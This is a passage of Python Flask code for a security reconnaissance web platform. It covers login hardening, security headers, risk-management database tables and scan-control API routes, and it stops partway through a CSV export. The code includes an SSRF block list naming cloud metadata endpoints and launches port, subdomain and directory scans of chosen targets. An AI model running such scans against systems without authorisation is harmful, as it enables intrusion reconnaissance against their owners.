from flask import Flask, render_template, request, jsonify, Response, session, redirect, url_for
from flask_cors import CORS
try:
    from flask_limiter import Limiter
    from flask_limiter.util import get_remote_address
    LIMITER_AVAILABLE = True
except ImportError:
    LIMITER_AVAILABLE = False
    Limiter = None
    get_remote_address = None
import json
import threading
import time
import socket
import ssl
import struct
import hashlib
import secrets
import re
import os
# import subprocess  # unused
from datetime import datetime
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed
from functools import wraps
from werkzeug.security import generate_password_hash, check_password_hash
import base64
from datetime import timedelta

try:
    from fpdf import FPDF
    FPDF_AVAILABLE = True
except ImportError:
    FPDF_AVAILABLE = False

try:
    from bs4 import BeautifulSoup
    BS4_AVAILABLE = True
except ImportError:
    BS4_AVAILABLE = False
    BeautifulSoup = None

try:
    import dns.resolver
    import dns.reversename
    import dns.exception
    DNS_AVAILABLE = True
except ImportError:
    DNS_AVAILABLE = False

try:
    import requests as req_lib
    REQUESTS_AVAILABLE = True
except ImportError:
    REQUESTS_AVAILABLE = False

try:
    import sqlite3 as sqlite3_mod
    SQLITE_AVAILABLE = True
except ImportError:
    SQLITE_AVAILABLE = False

app = Flask(__name__)
# ─── F-09: Persist SECRET_KEY across restarts to avoid invalidating sessions ─
_KEY_FILE = os.path.join(os.path.dirname(__file__), '.secret_key')
if os.environ.get('SECRET_KEY'):
    app.secret_key = os.environ['SECRET_KEY']
elif os.path.exists(_KEY_FILE):
    app.secret_key = open(_KEY_FILE, 'rb').read()
else:
    app.secret_key = secrets.token_hex(32)
    try:
        with open(_KEY_FILE, 'w') as f:
            f.write(app.secret_key)
        os.chmod(_KEY_FILE, 0o600)
    except Exception:
        pass

# ─── F-06: Tighten session cookie security ─────────────────────────────────
app.config.update(
    SESSION_COOKIE_HTTPONLY=True,
    SESSION_COOKIE_SAMESITE='Strict',
    SESSION_COOKIE_SECURE=os.environ.get('SESSION_COOKIE_SECURE', '0') == '1',
    MAX_CONTENT_LENGTH=10 * 1024 * 1024,  # 10 MB request body limit (F-14)
    JSON_SORT_KEYS=False,
)

# ─── F-08: Restrict CORS to configured origins (default: same-origin only) ─
_ALLOWED_ORIGINS = [o.strip() for o in os.environ.get('CORS_ALLOWED_ORIGINS', '').split(',') if o.strip()]
if _ALLOWED_ORIGINS:
    CORS(app, supports_credentials=True, origins=_ALLOWED_ORIGINS)
else:
    # No cross-origin allowed by default; this is safer for a local-first app
    CORS(app, supports_credentials=True, origins=[])

# ─── F-10: Security headers via after_request hook ─────────────────────────
@app.after_request
def _set_security_headers(response):
    response.headers.setdefault('X-Content-Type-Options', 'nosniff')
    response.headers.setdefault('X-Frame-Options', 'DENY')
    response.headers.setdefault('Referrer-Policy', 'strict-origin-when-cross-origin')
    response.headers.setdefault('Permissions-Policy', 'geolocation=(), microphone=(), camera=()')
    # CSP: allow same-origin only; app does not load external scripts beyond Material Symbols
    csp = (
        "default-src 'self'; "
        "img-src 'self' data:; "
        "style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; "
        "font-src 'self' https://fonts.gstatic.com data:; "
        "script-src 'self' 'unsafe-inline'; "
        "connect-src 'self'; "
        "frame-ancestors 'none'; "
        "base-uri 'self'; "
        "form-action 'self'"
    )
    response.headers.setdefault('Content-Security-Policy', csp)
    if app.config.get('SESSION_COOKIE_SECURE'):
        response.headers.setdefault('Strict-Transport-Security', 'max-age=31536000; includeSubDomains')
    # Remove server-identifying headers
    response.headers.pop('Server', None)
    response.headers.pop('X-Powered-By', None)
    return response

# ─── F-06: Origin / Referer check for state-changing requests ──────────────
_SAFE_METHODS = {'GET', 'HEAD', 'OPTIONS'}

@app.before_request
def _check_same_origin():
    if request.method in _SAFE_METHODS:
        return None
    # Allow login (no session yet) and logout (no auth needed) to bypass
    # the check ONLY for safe GET; for POST, still require same-origin to
    # block cross-origin login attempts (CSRF protection).
    if request.path in ('/login', '/logout') and request.method == 'GET':
        return None
    origin = request.headers.get('Origin')
    referer = request.headers.get('Referer')
    host = request.host_url.rstrip('/')
    if origin:
        if origin.rstrip('/') != host:
            return jsonify({'status': 'error', 'message': 'Cross-origin request blocked'}), 403
    elif referer:
        from urllib.parse import urlparse
        ref = urlparse(referer)
        if f"{ref.scheme}://{ref.netloc}" != host.rstrip('/'):
            return jsonify({'status': 'error', 'message': 'Cross-origin request blocked'}), 403
    return None

LOCK = threading.Lock()

# ─── F-14: Rate limiting ─────────────────────────────────────────────────────
if LIMITER_AVAILABLE:
    limiter = Limiter(
        key_func=get_remote_address,
        app=app,
        default_limits=[],
        storage_uri='memory://',
    )
else:
    limiter = None

scan_state = {
    'scanning': False, 'scan_start': 0, 'target': '',
    'elapsed': '00:00:00',
    'progress': {'dns':0,'sub':0,'ssl':0,'ports':0,'headers':0,'tech':0,'whois':0,'dirs':0,'js':0,'wayback':0,'emailsec':0,'takeover':0,'cloud':0,'supplychain':0,'cors':0,'kev':0,'correlation':0,'vulnscan':0,'darkweb':0,'netsec':0,'compliance':0,'monitoring':0,'firewall':0,'botcheck':0,'ddos':0,'crawl':0,'waf':0,'apisec':0,'secrets':0,'headeradv':0},
    'logs': [], 'findings': [], 'finding_status': {},
    'stats': {'critical':0,'high':0,'medium':0,'low':0,'info':0},
    'assets': [], 'dns_data': {}, 'ssl_data': {}, 'tech_data': {},
    'header_data': {}, 'whois_data': {}, 'port_data': [], 'git_data': {},
    'sensitive_data': {}, 'risk_score': 0, 'risk_breakdown': [],
    'threat_model': [], 'manual_pentest': [], 'hardening_checks': [],
    'threat_intel': [], 'siem_logs': [], 'dir_data': [], 'js_endpoints': [],
    'wayback_urls': [], 'emailsec_data': {}, 'takeover_data': [],
    'cloud_data': [], 'supplychain_data': [], 'cors_data': {}, 'kev_data': [],
    'correlation_chains': [], 'vulnscan_data': {}, 'darkweb_data': {},
    'netsec_data': {}, 'compliance_data': {}, 'monitoring_data': {},
    'github_leak_data': {}, 'graph_data': {}, 'crawl_data': {},
    'waf_fingerprint_data': {}, 'api_security_data': {}, 'secrets_data': {}, 'header_adv_data': {},
    'schedule': {'enabled':False,'interval':'off','target':'','last_run':None,'next_run':None},
    'schedule_logs': [], 'webhook_api_key': secrets.token_hex(16),
    'status_history': [], 'batch_targets': [], 'flow_data': {}
}

def log(level, message):
    ts = datetime.now().strftime('%H:%M:%S')
    entry = {'type': level, 'message': message, 'time': ts}
    with LOCK:
        scan_state['logs'].append(entry)
        if len(scan_state['logs']) > 1000:
            scan_state['logs'] = scan_state['logs'][-1000:]
    print(f'[{ts}] [{level.upper()}] {message}')

# ─── SQLITE PERSISTENCE ─────────────────────────────────────────────────────
DB_PATH = os.path.join(os.path.dirname(__file__), 'infosec.db')

def init_db():
    if not SQLITE_AVAILABLE:
        return
    with sqlite3_mod.connect(DB_PATH) as conn:
        # Create tables if they don't exist
        conn.execute("""
            CREATE TABLE IF NOT EXISTS findings (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                scan_id TEXT, target TEXT, sev TEXT, title TEXT, sub TEXT,
                asset TEXT, cve TEXT, cvss TEXT, exploit TEXT, poc_link TEXT,
                owasp TEXT, mitre TEXT, details TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS scan_history (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                scan_id TEXT UNIQUE, target TEXT, status TEXT,
                risk_score REAL, total_findings INTEGER,
                stats TEXT, created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS webhook_config (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                channel TEXT, webhook_url TEXT, enabled INTEGER DEFAULT 0
            )
        """)
        
        # Add missing columns to findings table if they don't exist (for schema migration)
        try:
            conn.execute("ALTER TABLE findings ADD COLUMN owasp TEXT")
        except sqlite3_mod.OperationalError:
            pass  # Column already exists
        try:
            conn.execute("ALTER TABLE findings ADD COLUMN mitre TEXT")
        except sqlite3_mod.OperationalError:
            pass  # Column already exists

        # ─── USERS TABLE (DB-backed authentication) ─────────────────────────
        conn.execute("""
            CREATE TABLE IF NOT EXISTS users (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                username TEXT UNIQUE NOT NULL,
                password_hash TEXT NOT NULL,
                is_admin INTEGER DEFAULT 1,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                last_login TIMESTAMP
            )
        """)

        # ─── RISK ASSESSMENT TABLES ──────────────────────────────────────────
        conn.execute("""
            CREATE TABLE IF NOT EXISTS assets (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                name TEXT UNIQUE,
                asset_type TEXT DEFAULT 'application',
                criticality INTEGER DEFAULT 3,
                data_class TEXT DEFAULT 'internal',
                business_owner TEXT,
                environment TEXT DEFAULT 'production',
                notes TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS risks (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                risk_id TEXT UNIQUE,
                title TEXT,
                description TEXT,
                asset_id INTEGER,
                asset_name TEXT,
                threat TEXT,
                vulnerability TEXT,
                methodology TEXT DEFAULT 'NIST',
                likelihood INTEGER DEFAULT 3,
                impact INTEGER DEFAULT 3,
                inherent_score INTEGER,
                inherent_level TEXT,
                control_effectiveness INTEGER DEFAULT 0,
                residual_likelihood INTEGER,
                residual_impact INTEGER,
                residual_score INTEGER,
                residual_level TEXT,
                treatment TEXT DEFAULT 'mitigate',
                treatment_plan TEXT,
                treatment_cost REAL DEFAULT 0,
                owner TEXT,
                review_date TEXT,
                status TEXT DEFAULT 'open',
                linked_findings TEXT,
                framework_refs TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
                updated_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS risk_treatments (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                risk_pk INTEGER,
                task TEXT,
                assignee TEXT,
                due_date TEXT,
                status TEXT DEFAULT 'pending',
                cost_estimate REAL DEFAULT 0,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS risk_acceptances (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                risk_pk INTEGER,
                approved_by TEXT,
                approver_role TEXT,
                justification TEXT,
                expiry_date TEXT,
                compensating_controls TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS kris (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                kri_id TEXT UNIQUE,
                name TEXT,
                description TEXT,
                category TEXT,
                formula TEXT,
                current_value REAL,
                threshold_green REAL,
                threshold_amber REAL,
                threshold_red REAL,
                trend TEXT,
                last_computed TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS kri_history (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                kri_id TEXT,
                value REAL,
                status TEXT,
                recorded_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS controls (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                control_id TEXT UNIQUE,
                name TEXT,
                description TEXT,
                framework TEXT,
                control_type TEXT,
                implementation_status TEXT DEFAULT 'not_implemented',
                effectiveness REAL DEFAULT 0,
                owner TEXT,
                last_tested TEXT
            )
        """)
        conn.execute("""
            CREATE TABLE IF NOT EXISTS risk_reviews (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                review_date TEXT,
                reviewer TEXT,
                notes TEXT,
                decisions TEXT,
                created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
            )
        """)
        # Seed a small set of baseline controls + KRIs on first run
        cur = conn.execute("SELECT COUNT(*) FROM controls").fetchone()[0]
        if cur == 0:
            for cid, name, fw, ctype in [
                ('CTRL-MFA-01', 'Multi-Factor Authentication', 'NIST IA-2', 'preventive'),
                ('CTRL-PATCH-01', 'Vulnerability Patching (Critical <= 7d)', 'NIST SI-2', 'corrective'),
                ('CTRL-BACKUP-01', 'Encrypted Offsite Backups', 'NIST CP-9', 'recovery'),
                ('CTRL-LOG-01', 'Centralized SIEM Logging', 'NIST AU-2', 'detective'),
                ('CTRL-NET-01', 'Network Segmentation', 'NIST SC-7', 'preventive'),
                ('CTRL-ENC-01', 'Encryption at Rest (AES-256)', 'NIST SC-28', 'preventive'),
                ('CTRL-ACC-01', 'Least Privilege Access Reviews', 'NIST AC-6', 'preventive'),
                ('CTRL-IR-01', 'Incident Response Plan & Testing', 'NIST IR-3', 'corrective'),
            ]:
                conn.execute(
                    "INSERT INTO controls(control_id,name,description,framework,control_type) VALUES (?,?,?,?,?)",
                    (cid, name, f'Baseline control: {name}', fw, ctype)
                )
        cur = conn.execute("SELECT COUNT(*) FROM kris").fetchone()[0]
        if cur == 0:
            for kid, name, desc, cat, formula, ga, am, rd in [
                ('KRI-01', 'Critical Findings Open > 30d', 'Number of unmitigated critical findings older than 30 days', 'Vulnerability', 'count(findings where sev=critical and age>30d)', 0, 2, 5),
                ('KRI-02', 'Mean Time to Remediate (days)', 'Average days from finding creation to mitigation', 'Vulnerability', 'avg(mitigated_at - created_at)', 7, 14, 30),
                ('KRI-03', 'Asset Coverage %', 'Percent of in-scope assets scanned in last 7 days', 'Asset', 'scanned_assets / total_assets * 100', 90, 70, 50),
                ('KRI-04', 'High-Risk Port Exposure', 'Count of high-risk ports (23,445,3389,3306,6379,27017) exposed', 'Network', 'count(open high_risk ports)', 0, 1, 3),
                ('KRI-05', 'Open Risks Above Appetite', 'Risks with residual score above organisational appetite', 'Risk', 'count(risks where residual > appetite)', 0, 2, 5),
                ('KRI-06', 'Expired Risk Acceptances', 'Acceptance records past their expiry date and not renewed', 'Governance', 'count(acceptances where expiry < today)', 0, 1, 3),
            ]:
                conn.execute(
                    "INSERT INTO kris(kri_id,name,description,category,formula,threshold_green,threshold_amber,threshold_red) VALUES (?,?,?,?,?,?,?,?)",
                    (kid, name, desc, cat, formula, ga, am, rd)
                )
    log('info', '[DB] SQLite initialized (with risk-assessment tables)')

init_db()

# ─── SSE EVENT STREAM ───────────────────────────────────────────────────────
SSE_EVENTS = []
SSE_EVENT_ID = 0
SSE_MAX_EVENTS = 500

def push_sse(event, data):
    global SSE_EVENT_ID
    with LOCK:
        SSE_EVENT_ID += 1
        SSE_EVENTS.append({'id': SSE_EVENT_ID, 'event': event, 'data': data})
        if len(SSE_EVENTS) > SSE_MAX_EVENTS:
            SSE_EVENTS[:] = SSE_EVENTS[-SSE_MAX_EVENTS:]

USERS = {}  # populated on first request (DB-backed)

def _load_users_from_db():
    """Refresh in-memory USERS dict from SQLite."""
    global USERS
    if not SQLITE_AVAILABLE:
        return
    try:
        with sqlite3_mod.connect(DB_PATH) as conn:
            conn.row_factory = sqlite3_mod.Row
            rows = conn.execute("SELECT username, password_hash FROM users").fetchall()
        USERS = {r['username']: r['password_hash'] for r in rows}
    except Exception as e:
        log('err', f'[AUTH] Could not load users from DB: {e}')

def _upsert_user(username, password):
    """Insert or update a user with a new hashed password."""
    if not SQLITE_AVAILABLE:
        return False
    try:
        with sqlite3_mod.connect(DB_PATH) as conn:
            conn.execute(
                "INSERT INTO users(username, password_hash) VALUES (?, ?) "
                "ON CONFLICT(username) DO UPDATE SET password_hash=excluded.password_hash",
                (username, generate_password_hash(password))
            )
        _load_users_from_db()
        return True
    except Exception as e:
        log('err', f'[AUTH] upsert user {username} failed: {e}')
        return False

def init_users():
    if USERS:
        return
    _load_users_from_db()
    if 'admin' in USERS:
        return  # already in DB
    env_pw = os.environ.get('ADMIN_PASSWORD')
    if env_pw:
        if len(env_pw) < 12:
            log('warn', '[AUTH] ADMIN_PASSWORD is shorter than 12 characters — consider a stronger password')
        if _upsert_user('admin', env_pw):
            log('info', '[AUTH] Loaded admin user from ADMIN_PASSWORD env var into DB')
    else:
        # F-01: never default to a known password. Generate a strong one, persist to DB, log it once.
        generated = secrets.token_urlsafe(18)
        if _upsert_user('admin', generated):
            log('warn', '=' * 72)
            log('warn', '[AUTH] No ADMIN_PASSWORD env var set. A random password has been generated:')
            log('warn', f'[AUTH]   admin / {generated}')
            log('warn', '[AUTH] The password is stored in the users table. To rotate: POST /api/auth/change_password')
            log('warn', '[AUTH] To set a fixed password: set ADMIN_PASSWORD env var or use the API.')
            log('warn', '=' * 72)

# Ensure users are loaded on startup
init_users()

def login_required(f):
    @wraps(f)
    def decorated(*args, **kwargs):
        if 'user' not in session:
            if request.is_json:
                return jsonify({'status': 'error', 'message': 'Authentication required'}), 401
            return redirect(url_for('login'))
        return f(*args, **kwargs)
    return decorated

LOGIN_ATTEMPTS = {}

@app.route('/login', methods=['GET', 'POST'])
@limiter.limit('10 per minute') if LIMITER_AVAILABLE else (lambda f: f)
def login():
    init_users()
    if 'user' in session:
        return redirect(url_for('index'))
    error = None
    if request.method == 'POST':
        ip = request.remote_addr or 'unknown'
        now = time.time()
        LOGIN_ATTEMPTS[ip] = [t for t in LOGIN_ATTEMPTS.get(ip, []) if now - t < 60]
        if len(LOGIN_ATTEMPTS[ip]) >= 10:
            return jsonify({'status': 'error', 'message': 'Too many attempts. Try again in 60 seconds.'}), 429
        LOGIN_ATTEMPTS[ip].append(now)
        data = request.get_json() or request.form
        username = data.get('username', '').strip().lower()
        password = data.get('password', '')
        if username in USERS and check_password_hash(USERS[username], password):
            session['user'] = username
            if SQLITE_AVAILABLE:
                try:
                    with sqlite3_mod.connect(DB_PATH) as conn:
                        conn.execute("UPDATE users SET last_login=CURRENT_TIMESTAMP WHERE username=?", (username,))
                except Exception:
                    pass
            if request.is_json:
                return jsonify({'status': 'ok', 'user': username})
            return redirect(url_for('index'))
        error = 'Invalid credentials'
        if request.is_json:
            return jsonify({'status': 'error', 'message': error}), 401
    return render_template('login.html', error=error)

@app.route('/')
@login_required
def index():
    return render_template('infosec_platform.html', username=session.get('user', 'admin'))

@app.route('/logout')
def logout():
    session.pop('user', None)
    return redirect(url_for('login'))

@app.route('/api/auth/check')
def auth_check():
    if 'user' in session:
        return jsonify({'authenticated': True, 'user': session['user']})
    # F-13: return 401 for unauthenticated to avoid username-enumeration / fingerprinting
    return jsonify({'authenticated': False}), 401

# ─── F-04: SSRF GUARD ────────────────────────────────────────────────────────
# Block IMDS and other metadata endpoints unconditionally; warn on private/loopback.
# Allow override via ALLOW_PRIVATE_TARGETS=1 for legitimate localhost testing.
import ipaddress
def _is_private_ip(ip_str):
    try:
        ip = ipaddress.ip_address(ip_str)
    except ValueError:
        return False
    # NAT64 well-known prefix (RFC 6052): 64:ff9b::/96
    # This is a PUBLIC, IANA-allocated translation prefix used by DNS64/NAT64
    # gateways to map IPv4 addresses to IPv6. It is NOT private. We extract
    # the embedded IPv4 and check THAT for SSRF risk instead.
    if ip.version == 6 and (ipaddress.ip_network('64:ff9b::/96', strict=False)
                            .overlaps(ipaddress.ip_network(str(ip) + '/128'))):
        embedded_v4 = '.'.join(str(int(ip) >> (8 * (3 - i)) & 0xFF) for i in range(4))
        try:
            return _is_private_ip(embedded_v4)
        except Exception:
            return False
    # Documentation prefix 2001:db8::/32 - public docs, allow
    if ip.version == 6 and ip in ipaddress.ip_network('2001:db8::/32'):
        return False
    return (
        ip.is_private or ip.is_loopback or ip.is_link_local
        or ip.is_reserved or ip.is_multicast or ip.is_unspecified
    )

_IMDS_IPS = {'169.254.169.254', 'fd00:ec2::254', '169.254.170.2'}  # AWS / Azure / ECS

def _check_target_for_ssrf(target):
    """Returns (error_message_or_None, warning_message_or_None)."""
    allow_private = os.environ.get('ALLOW_PRIVATE_TARGETS', '0') == '1'
    # Direct IP literal
    try:
        ip = ipaddress.ip_address(target)
        if str(ip) in _IMDS_IPS:
            return f'Scan target {target} is a cloud metadata endpoint and is always blocked', None
        if _is_private_ip(str(ip)) and not allow_private:
            return f'Scan target {ip} is in a private/reserved range. Set ALLOW_PRIVATE_TARGETS=1 to allow.', None
        return None, None
    except ValueError:
        pass
    # Hostname — resolve and check
    try:
        import socket as _s
        infos = _s.getaddrinfo(target, None)
        for fam, *_rest, sockaddr in infos:
            ip_str = sockaddr[0]
            if ip_str in _IMDS_IPS:
                return f'Scan target {target} resolves to a cloud metadata endpoint and is blocked', None
            if _is_private_ip(ip_str) and not allow_private:
                return f'Scan target {target} resolves to private/reserved IP {ip_str}. Set ALLOW_PRIVATE_TARGETS=1 to allow.', None
        return None, None
    except Exception as e:
        return f'Could not resolve scan target: {e}', None


@app.route('/api/start_scan', methods=['POST'])
@login_required
@limiter.limit('5 per hour') if LIMITER_AVAILABLE else (lambda f: f)
def start_scan():
    global scan_state

    if scan_state['scanning']:
        return jsonify({'status': 'already_scanning'})

    data = request.get_json() or {}
    target = data.get('target', '').strip().lower()
    target = re.sub(r'^https?://', '', target).split('/')[0]

    if not target:
        return jsonify({'status': 'error', 'message': 'No target provided'}), 400

    # F-04: SSRF guard — block IMDS and warn on private ranges
    ssrf_err, ssrf_warn = _check_target_for_ssrf(target)
    if ssrf_err:
        return jsonify({'status': 'error', 'message': ssrf_err}), 400
    if ssrf_warn:
        log('warn', f'[SSRF] {ssrf_warn}')

    # Reset state
    with LOCK:
        scan_state.update({
            'scanning': True,
            'scan_start': time.time(),
            'progress': {k: 0 for k in scan_state['progress']},
            'logs': [],
            'elapsed': '00:00:00',
            'target': target,
            'findings': [],
            'stats': {'critical': 0, 'high': 0, 'medium': 0, 'low': 0, 'info': 0},
            'finding_status': {},
            'assets': [],
            'dns_data': {},
            'ssl_data': {},
            'tech_data': {},
            'header_data': {},
            'whois_data': {},
            'port_data': [],
            'git_data': {},
            'sensitive_data': {},
            'risk_score': 0,
            'threat_model': [],
            'manual_pentest': [],
            'hardening_checks': [],
            'threat_intel': [],
            'siem_logs': [],
            'dir_data': [],
            'js_endpoints': [],
            'wayback_urls': [],
            'emailsec_data': {},
            'takeover_data': [],
            'cloud_data': [],
            'supplychain_data': [],
            'cors_data': {},
            'kev_data': [],
            'correlation_chains': [],
            'vulnscan_data': {},
            'darkweb_data': {},
            'netsec_data': {},
            'compliance_data': {},
            'monitoring_data': {},
            'github_leak_data': {},
            'firewall_data': {},
            'botcheck_data': {},
            'ddos_data': {},
            'graph_data': {},
            'crawl_data': {},
            'waf_fingerprint_data': {},
            'api_security_data': {},
            'secrets_data': {},
            'header_adv_data': {}
        })

    initialize_lifecycle_data(target)

    threading.Thread(target=run_full_scan, args=(target,), daemon=True).start()
    threading.Thread(target=run_timer, daemon=True).start()

    return jsonify({'status': 'scan_started', 'target': target})


@app.route('/api/stop_scan', methods=['POST'])
@login_required   # F-03
@limiter.limit('30 per minute') if LIMITER_AVAILABLE else (lambda f: f)
def stop_scan():
    with LOCK:
        scan_state['scanning'] = False
    return jsonify({'status': 'stopped'})



@app.route('/api/status')
@login_required
def get_status():
    with LOCK:
        return jsonify({
            'scanning': scan_state['scanning'],
            'progress': scan_state['progress'],
            'logs': scan_state['logs'][-100:],
            'elapsed': scan_state['elapsed'],
            'stats': scan_state['stats'],
            'risk_score': scan_state['risk_score'],
            'target': scan_state['target'],
            'asset_count': len(scan_state['assets']),
        })


@app.route('/api/webhook/key', methods=['POST'])
@login_required
@limiter.limit('3 per hour') if LIMITER_AVAILABLE else (lambda f: f)
def regenerate_webhook_key():
    """Regenerate webhook API key (F-12: only returned on rotation, never on GET)"""
    with LOCK:
        scan_state['webhook_api_key'] = secrets.token_hex(16)
        key = scan_state['webhook_api_key']
    return jsonify({'status': 'ok', 'api_key': key})


# F-12: GET no longer returns the current key. It now returns a masked fingerprint
# (first 4 + last 4 chars) for confirmation that a key is configured, without
# disclosing the secret itself.
@app.route('/api/webhook/key', methods=['GET'])
@login_required
def get_webhook_key():
    with LOCK:
        k = scan_state['webhook_api_key']
    return jsonify({
        'status': 'ok',
        'key_fingerprint': (k[:4] + '…' + k[-4:]) if len(k) >= 8 else '••••',
        'rotated_at': None,
        'note': 'Use POST to rotate. The full key is shown only on rotation.'
    })


@app.route('/api/findings/<finding_id>/status', methods=['POST'])
@login_required
def update_finding_status(finding_id):
    data = request.get_json() or {}
    new_status = data.get('status', 'open')
    note = data.get('note', '')
    valid = {'open', 'mitigated', 'accepted', 'false_positive', 'in_progress'}
    if new_status not in valid:
        return jsonify({'status': 'error', 'message': f'Invalid status. Must be one of: {",".join(valid)}'}), 400
    with LOCK:
        old = scan_state['finding_status'].get(finding_id, {})
        scan_state['finding_status'][finding_id] = {
            'status': new_status,
            'ts': datetime.now().isoformat(),
            'note': note,
            'previous': old.get('status', 'open')
        }
    return jsonify({'status': 'ok', 'finding_id': finding_id, 'new_status': new_status})


@app.route('/api/vulnmgmt/dashboard')
@login_required
def vulnmgmt_dashboard():
    with LOCK:
        findings = list(scan_state['findings'])
        statuses = dict(scan_state['finding_status'])
        history = list(scan_state['status_history'])
    total = len(findings)
    by_status = {'open': 0, 'mitigated': 0, 'accepted': 0, 'false_positive': 0, 'in_progress': 0, 'unknown': 0}
    for f in findings:
        fid = f.get('id', '')
        s = statuses.get(fid, {}).get('status', 'open')
        if s in by_status:
            by_status[s] += 1
        else:
            by_status['unknown'] += 1
    resolved = by_status['mitigated'] + by_status['accepted'] + by_status['false_positive']
    rem_rate = round(resolved / total * 100, 1) if total > 0 else 0
    open_count = by_status['open'] + by_status['in_progress']

    # MTTR: average time from finding creation to status change for mitigated ones
    mttr_hours = 0
    mttr_count = 0
    for f in findings:
        fid = f.get('id', '')
        s = statuses.get(fid, {})
        if s.get('status') in ('mitigated', 'accepted') and s.get('ts') and f.get('ts'):
            try:
                created = datetime.fromisoformat(f['ts'].replace('Z', ''))
                resolved_ts = datetime.fromisoformat(s['ts'].replace('Z', ''))
                diff = (resolved_ts - created).total_seconds() / 3600
                mttr_hours += diff
                mttr_count += 1
            except Exception:
                pass
    mttr = round(mttr_hours / mttr_count, 1) if mttr_count > 0 else None

    # Trend: sev breakdown over time (from history snapshots)
    if not history:
        history = [{'date': datetime.now().strftime('%Y-%m-%d'), 'open': open_count, 'mitigated': resolved, 'total': total}]

    return jsonify({
        'status': 'ok',
        'total': total,
        'by_status': by_status,
        'open': open_count,
        'resolved': resolved,
        'remediation_rate': rem_rate,
        'mttr_hours': mttr,
        'trend': history[-30:]
    })


@app.route('/api/findings')
@login_required
def get_findings():
    sev_filter = request.args.get('sev', 'all')
    with LOCK:
        findings = scan_state['findings']
        statuses = dict(scan_state['finding_status'])
    if sev_filter != 'all':
        findings = [f for f in findings if f['sev'] == sev_filter]
    findings_sorted = sorted(findings, key=lambda x: {'critical': 0, 'high': 1, 'medium': 2, 'low': 3, 'info': 4}.get(x['sev'], 5))
    return jsonify({'findings': findings_sorted, 'total': len(findings_sorted), 'statuses': statuses})


@app.route('/api/details')
@login_required
def get_details():
    with LOCK:
        return jsonify({
            'dns': scan_state['dns_data'],
            'ssl': scan_state['ssl_data'],
            'tech': scan_state['tech_data'],
            'headers': scan_state['header_data'],
            'whois': scan_state['whois_data'],
            'ports': scan_state['port_data'],
            'assets': scan_state['assets'],
            'threat_model': scan_state['threat_model'],
            'manual_pentest': scan_state['manual_pentest'],
            'hardening_checks': scan_state['hardening_checks'],
            'threat_intel': scan_state['threat_intel'],
            'siem_logs': scan_state['siem_logs'],
            'git_data': scan_state.get('git_data', {}),
            'sensitive_data': scan_state.get('sensitive_data', {}),
            'takeover': scan_state.get('takeover_data', []),
            'cloud': scan_state.get('cloud_data', []),
            'supplychain': scan_state.get('supplychain_data', []),
            'cors': scan_state.get('cors_data', {}),
            'kev': scan_state.get('kev_data', []),
            'correlation': scan_state.get('correlation_chains', []),
            'vulnscan': scan_state.get('vulnscan_data', {}),
            'darkweb': scan_state.get('darkweb_data', {}),
            'netsec': scan_state.get('netsec_data', {}),
            'compliance': scan_state.get('compliance_data', {}),
            'monitoring': scan_state.get('monitoring_data', {}),
            'github_leaks': scan_state.get('github_leak_data', {}),
            'firewall': scan_state.get('firewall_data', {}),
            'botcheck': scan_state.get('botcheck_data', {}),
            'ddos': scan_state.get('ddos_data', {}),
            'graph': scan_state.get('graph_data', {}),
            'crawl': scan_state.get('crawl_data', {}),
            'waffp': scan_state.get('waf_fingerprint_data', {}),
            'apisec': scan_state.get('api_security_data', {}),
            'secrets': scan_state.get('secrets_data', {}),
            'headeradv': scan_state.get('header_adv_data', {}),
        })

@app.route('/api/export/json', methods=['POST'])
@login_required
def export_json():
    target = scan_state['target'] or 'unknown'
    with LOCK:
        data = {
            'meta': {
                'tool': 'INFOSEC Recon Platform',
                'target': target,
                'scan_date': datetime.now().isoformat(),
                'elapsed': scan_state['elapsed'],
                'risk_score': scan_state['risk_score'],
            },
            'stats': scan_state['stats'],
            'findings': scan_state['findings'],
            'dns': scan_state['dns_data'],
            'ssl': scan_state['ssl_data'],
            'technologies': scan_state['tech_data'],
            'open_ports': scan_state['port_data'],
            'subdomains': scan_state['assets'],
            'whois': scan_state['whois_data'],
        }
    resp = Response(
        json.dumps(data, indent=2),
        mimetype='application/json',
        headers={'Content-Disposition': f'attachment; filename=infosec_{target}_{datetime.now().strftime("%Y%m%d_%H%M%S")}.json'}
    )
    return resp


@app.route('/api/export/csv', methods=['POST'])
@login_required
def export_csv():
    target = scan_state['target'] or 'unknown'
    with LOCK:
        findings = scan_state['findings']
    lines = ['Severity,Title,Asset,CVE,CVSS,Exploit,Description,Timestamp']
    for f in findings:
